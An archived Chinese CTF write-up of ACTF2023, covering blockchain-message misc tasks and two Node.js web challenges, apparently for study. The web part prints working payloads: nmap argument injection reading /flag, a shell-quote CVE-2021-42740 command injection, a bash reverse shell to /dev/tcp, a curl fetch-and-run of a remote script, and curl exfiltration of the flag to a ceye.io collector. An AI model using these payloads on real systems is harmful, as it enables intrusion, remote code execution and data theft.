---
title: ACTF2023 WriteUp by shenghuo2
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/actf2023-writeup-by-shenghuo2
published_at: '2023-10-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
- Web
- Misc
summary: Intro 出题人有没有听见misc手的悲鸣？ 你有没有感受到CTFer在分崩离析？ 你是否想过misc不再是misc，CTF不再是CTF？
license: 版权归原作者所有
content_hash: sha256:55c8a4c4309fd6e707e1baf5488a88d84d26c489534883cd19befe2de0ef4285
---

> **原文标题**：ACTF2023 WriteUp by shenghuo2
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/actf2023-writeup-by-shenghuo2>
> **发布日期**：2023-10-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-10-31，文中内容可能已过时。

Intro

> 出题人有没有听见misc手的悲鸣？
>
> 你有没有感受到CTFer在分崩离析？
>
> 你是否想过misc不再是misc，CTF不再是CTF？

## misc

### SIGNIN: 东方原神大学

> 1944 年，英国剑桥大学著名生物化学家李约瑟来到**浙江大学**，并盛赞浙江大学是“**东方剑桥**”，浙大也通过矢志不渝的发展和进步，证明了自己的含金量。
>
> 2020 年，开放冒险游戏**原神**横空出世，世界各地的游戏玩家都被这个具有宏大世界观并蕴含丰富中华传统文化的佳作所吸引，就连 AAA 战队的指导老师 BlackWhite 都赞其颇有**塞尔达**之神韵。
>
> 在接下来的几年间，各大高校间兴起了一阵**原神大学**之风，**中国石油大学**轻添寥寥数笔，便将自己的校名改为了**中国原神大学**，而**哈尔滨工业大学**也接下了建设**提瓦特工业大学**的光荣使命，众多学校也进入了原神大学称号的抢夺战之中。然而，作为全国排名第三的大学，浙江大学还没有自己的原神大学称号。这时浙江大学 AAA 的队员们想起了李约瑟对浙大“东方剑桥”的盛赞，恍然大悟，浙江大学不就是东方原神大学吗！
>
> 所以，[欢迎来到东方提瓦特大陆](http://www.xn--xhq37kn7ezrcr9tfw2a.com/)

```
curl http://www.东方原神大学.com/
```

![image-20231028205627227](./images/01.webp)

```
ACTF{w2Lc0Me_2_@ctF2o23#azUr3_A$$asS1N_alIiaNc3}
```

### AMOP 1

> [FISCO BCOS](https://github.com/FISCO-BCOS/FISCO-BCOS/tree/v2.9.1) is a blockchain that allows you to pass messages.
>
> Access `120.46.58.72:30201` for the channel endpoint.

README

> The flag consists of two parts.
>
> - The first part is broadcasted by AMOP *publically* with the title `flag1`.
> - The second part is broadcasted by AMOP *privately* with the title `flag2`.
>   - while the subscriber’s privkey is attached
>
> BTW,
>
> 1. The sdk folder provides you with necessary files to interact with the node.
> 2. The fisco-bcos version is `2.9.1`.
> 3. The remote broadcast message uses [java-sdk-demo](https://github.com/FISCO-BCOS/java-sdk-demo) main-2.0

根据题目描述，去build一份jar(这里要注意题目用的是`main-2.0`)

```
git clone https://github.com/FISCO-BCOS/java-sdk-demo
cd java-sdk-demo
git checkout main-2.0
bash gradlew build
```

然后按照https://github.com/FISCO-BCOS/java-sdk-demo/blob/main-2.0/docs/README_CN.md

配置一下证书

然后根据官方文档去连接**TOPIC**就行

<https://fisco-bcos-documentation.readthedocs.io/zh-cn/latest/docs/sdk/java_sdk/amop.html>

```bash
❯  java -cp "apps/*:lib/*:conf/" org.fisco.bcos.sdk.demo.amop.tool.AmopSubscriber flag1
Start test
Step 2:Receive msg, time: 2023-10-28 09:30:29topic:flag1 content:ACTF{Con5oR7ium_B1ock_
```

获得Public的flag1

不过Private的flag2不能用`AmopSubscriberPrivate` 方法获取，因为这个方法要用PEM或者p12的private key

而题目给的`privkey`是

```
2665bf1dcd6ec3c77f769d1299c2a2ffe616964a81b634c932914ce92d4c2dd7
```

经过查阅源码，找到了`AmopSubscriberPrivateByKey`方法

Usage:

```bash
java -cp 'conf/:lib/*:apps/*' org.fisco.bcos.sdk.demo.amop.tool.AmopSubscriberPrivateByKey generateKeyFile keyFileName
java -cp 'conf/:lib/*:apps/*' org.fisco.bcos.sdk.demo.amop.tool.AmopSubscriberPrivateByKey subscribe topicName privateKeyFile
java -cp 'conf/:lib/*:apps/*' org.fisco.bcos.sdk.demo.amop.tool.AmopSubscriberPrivateByKey publish [topicName] [isBroadcast: true/false] [sendedContent] [count] [publicKeyFile1] [publicKeyFile2] ...
```

使用这个方法获得flag2

```bash
❯ java -cp "apps/*:lib/*:conf/" org.fisco.bcos.sdk.demo.amop.tool.AmopSubscriberPrivateByKey subscribe flag2 privkey
Start test
Step 2:Receive msg, time: 2023-10-28 13:26:09topic:flag2 content:cHAiN_sO_INterESt1NG}
```

```
ACTF{Con5oR7ium_B1ock_cHAiN_sO_INterESt1NG}
```

## web

### MyGO’s Live!!!!!

> Chosen websites for new-type fans of the band *MyGO!!!!!* .
> The newest and the hottest (最新最热)!
> 「 迷子でもいい、前へ進め───。」
> Link: http://124.70.33.170:24000/
> Author: yyy
> Auto restarting: every 10 mins.

nodejs题 审一下源码

```
app.get('/checker', (req, res) => {
  let url = req.query.url;

  if (url) {
    if (url.length > 60) {
      res.send("我喜欢你");
      return;
    }
    url = [...url].map(escaped).join("");
    console.log(url);

    let host;
    let port;
    if (url.includes(":")) {
      const parts = url.split(":");
      host = parts[0];
      port = parts.slice(1).join(":");
    } else {
      host = url;
    }
    let command = "";
    // console.log(host);
    // console.log(port);

    if (port) {
      if (isNaN(parseInt(port))) {
        res.send("我喜欢你");
        return;
      }
      command = ["nmap", "-p", port, host].join(" "); // Construct the shell command
    } else {
      command = ["nmap", "-p", "80", host].join(" ");
    }

    var fdout = fs.openSync('stdout.log', 'a');
    var fderr = fs.openSync('stderr.log', 'a');
    nmap = spawn("bash", ["-c", command], {stdio: [0,fdout,fderr] } );

    nmap.on('exit', function (code) {
      console.log('child process exited with code ' + code.toString());
      if (code !== 0) {
        let data = fs.readFileSync('stderr.log');
        console.error(`Error executing command: ${data}`);
        res.send(`Error executing command!!! ${data}`);
      } else {
        let data = fs.readFileSync('stdout.log');
        console.error(`Ok: ${data}`);
        res.send(`${data}`);
      }
    });
  }
```

关键的命令部分

路由是checker

```
/checker?url=-iL%09/flag-????????????????
```

用`-iL`读一下文件，然后再构造一个能报错的命令

去触发

```
 fs.readFileSync('stderr.log');
```

比如

```
/checker?url=-iL
```

得到flag

```
WARNING: No targets were specified, so 0 hosts scanned.
Failed to resolve "ACTF{s1nc3_I_c4N_d0_anyThin9_1f_I_c4n}".
WARNING: No targets were specified, so 0 hosts scanned.
nmap: option requires an argument -- 'i'
See the output of nmap -h for a summary of options.
```

### ~~Ave Mujica’s Masquerade~~

> NOTE: Recommend to have a look at “MyGO’s Live!!!!!” first.
> You are a ghost, I am a ghost.
> Revue Starlight or The Phantom of the Opera.
> Enhancement: no echoes, internal network.
> 「お幸せに」
> Link: http://124.70.33.170:24001/
> Author: yyy
> Auto restarting: every 10 mins.
> NOTE: Not a revenge but a totally different challenge :)

> 由于XCTF都是公共靶机
>
> 有的队在往`index.html`写flag的时候，就被别的队看到flag了
>
> 属于是蹭车了 不过没交flag

再来看源码

```
app.get('/checker', (req, res) => {
  let url = req.query.url;

  if (url) {

    let host;
    let port;

    // MakE it Safer!!!!!
    if (url.includes(":")) {
      const parts = url.split(":");
      host = parts[0];
      port = parts.slice(1).join(":");
    } else {
      host = url;
    }
    if (port) {
      command = shellQuote.quote(["nmap", "-p", port, host]); // Construct the shell command
    } else {
      command = shellQuote.quote(["nmap", "-p", "80", host]);
    }
    nmap = spawn("bash", ["-c", command]);
    console.log(command);

    nmap.on('exit', function (code) {
      console.log('child process exited with code ' + code.toString());
      if (code !== 0) {
        res.send(`Error executing command!!!`);
      } else {
        res.send(`Ok...`);
      }
    });

  } else {
    res.send('No parameter provided.');
  }
});
```

这次得不到任何有用的回显了，只能外带

或者 覆盖到`/app/public/index.html`上

看题目描述里的**internal network** 我还以为不能出网，后来发现可以反弹shell

关于引用的 `shell-quote` 库

查看package.json可以知道

```
"shell-quote": "1.7.2"
```

查询可知1.7.2有 CVE-2021-42740

<https://wh0.github.io/2021/10/28/shell-quote-rce-exploiting.html>

在1.7.2及以前版本，quote的逻辑是对非`[A-z]:`的字符进行处理，

这样就给`:`留下了机会

利用的是`的内敛执行，以及英文冒号不被过滤

比如

```mysql
`:`whoami``:`
```

看上去还有，另一个问题

在nmap命令执行的时候，-p后面参数不对就会停止运行

![image-20231031130742272](./images/02.webp)

但是内敛执行是先执行内部的命令，所以这个无关紧要

再来看Dockerfile

```
RUN apt install -y nmap python3-pip python3 wget curl
```

在build镜像的时候就安装了curl和wget，那肯定是题目所需

这里写了两个思路，对于有vps和无vps的

#### 反弹shell

准备个bash反弹shell

```
bash -i >& /dev/tcp/ip/端口 0>&1
```

然后

```
curl blog.shenghuo2.top/shell.html -o /tmp/shenghuo2.sh
```

用$IFS代替空格

exp

```
/checker?url=127.0.0.1:`:`curl$IFS\blog.shenghuo2.top/shell.html$IFS-o$IFS/tmp/shenghuo2.sh``:`
```

再反弹shell

```
/checker?url=127.0.0.1:`:`curl$IFS\blog.shenghuo2.top/shell.html$IFS-o$IFS/tmp/shenghuo2.sh``:`
```

![image-20231031131546325](./images/03.webp)

#### curl外带

准备一个ceye的地址，接受http记录

```
curl http://uoi23u.ceye.io/`cat /flag-*|base64`
```

然后还是用那个方法传，执行

```
/checker?url=127.0.0.1:`:`curl$IFS\blog.shenghuo2.top/shell2.html$IFS-o$IFS/tmp/shenghuo2.sh``:`
```

```
/checker?url=127.0.0.1:`:`bash$IFS/tmp/shenghuo2.sh``:`
```

![image-20231031133331094](./images/04.webp)

![image-20231031133354496](./images/05.webp)
